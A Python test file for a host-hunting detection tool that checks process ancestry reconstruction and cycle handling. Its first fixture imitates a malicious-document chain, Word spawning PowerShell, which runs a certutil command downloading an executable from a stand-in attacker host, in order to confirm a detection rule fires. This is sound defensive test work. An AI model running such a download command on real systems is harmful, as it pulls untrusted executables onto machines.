"""Tests for Milestone 3: process tree reconstruction."""

from __future__ import annotations

from pathlib import Path

from hosthunt.detect import DetectionEngine
from hosthunt.detect.process_tree import ProcessTree
from hosthunt.models import NormalizedEvent

RULES_DIR = Path(__file__).resolve().parent.parent / "rules"


def test_process_tree_full_ancestry_chain() -> None:
    events = [
        NormalizedEvent(
            id=1,
            timestamp="2024-05-01T10:00:00Z",
            host="WS-01",
            event_id=1,
            process_guid="{g-explorer}",
            parent_process_guid="{g-userinit}",
            image=r"C:\Windows\explorer.exe",
            parent_image=r"C:\Windows\System32\userinit.exe",
        ),
        NormalizedEvent(
            id=2,
            timestamp="2024-05-01T10:00:05Z",
            host="WS-01",
            event_id=1,
            process_guid="{g-word}",
            parent_process_guid="{g-explorer}",
            image=r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
            parent_image=r"C:\Windows\explorer.exe",
        ),
        NormalizedEvent(
            id=3,
            timestamp="2024-05-01T10:00:10Z",
            host="WS-01",
            event_id=1,
            process_guid="{g-ps}",
            parent_process_guid="{g-word}",
            image=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            parent_image=r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
            command_line="powershell.exe -NoP",
        ),
        NormalizedEvent(
            id=4,
            timestamp="2024-05-01T10:00:15Z",
            host="WS-01",
            event_id=1,
            process_guid="{g-certutil}",
            parent_process_guid="{g-ps}",
            image=r"C:\Windows\System32\certutil.exe",
            parent_image=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            command_line="certutil.exe -urlcache -f http://evil.example/x.exe C:\\Temp\\x.exe",
        ),
    ]

    tree = ProcessTree(events)
    chain = tree.get_ancestry_names(events[3])
    assert chain == ["userinit.exe", "explorer.exe", "WINWORD.EXE", "powershell.exe", "certutil.exe"]

    # Root key matches across child alerts in the same tree
    assert tree.get_root_key(events[2]) == tree.get_root_key(events[3])

    engine = DetectionEngine.from_dirs(RULES_DIR)
    alerts = engine.evaluate_events(events)
    for al in alerts:
        ev = next(e for e in events if e.id == al.event_id)
        al.process_chain = tree.get_ancestry_names(ev)

    cert_alert = next(a for a in alerts if a.rule_id == "hh-0003-certutil-download-decode")
    assert cert_alert.process_chain[-4:] == ["explorer.exe", "WINWORD.EXE", "powershell.exe", "certutil.exe"]


def test_process_tree_handles_cycles_safely() -> None:
    events = [
        NormalizedEvent(
            id=1,
            timestamp="2024-05-01T10:00:00Z",
            host="WS-01",
            event_id=1,
            process_guid="{loop-1}",
            parent_process_guid="{loop-2}",
            image=r"C:\Temp\a.exe",
        ),
        NormalizedEvent(
            id=2,
            timestamp="2024-05-01T10:00:01Z",
            host="WS-01",
            event_id=1,
            process_guid="{loop-2}",
            parent_process_guid="{loop-1}",
            image=r"C:\Temp\b.exe",
        ),
    ]
    tree = ProcessTree(events)
    chain = tree.get_ancestry_names(events[1])
    assert chain == ["a.exe", "b.exe"]
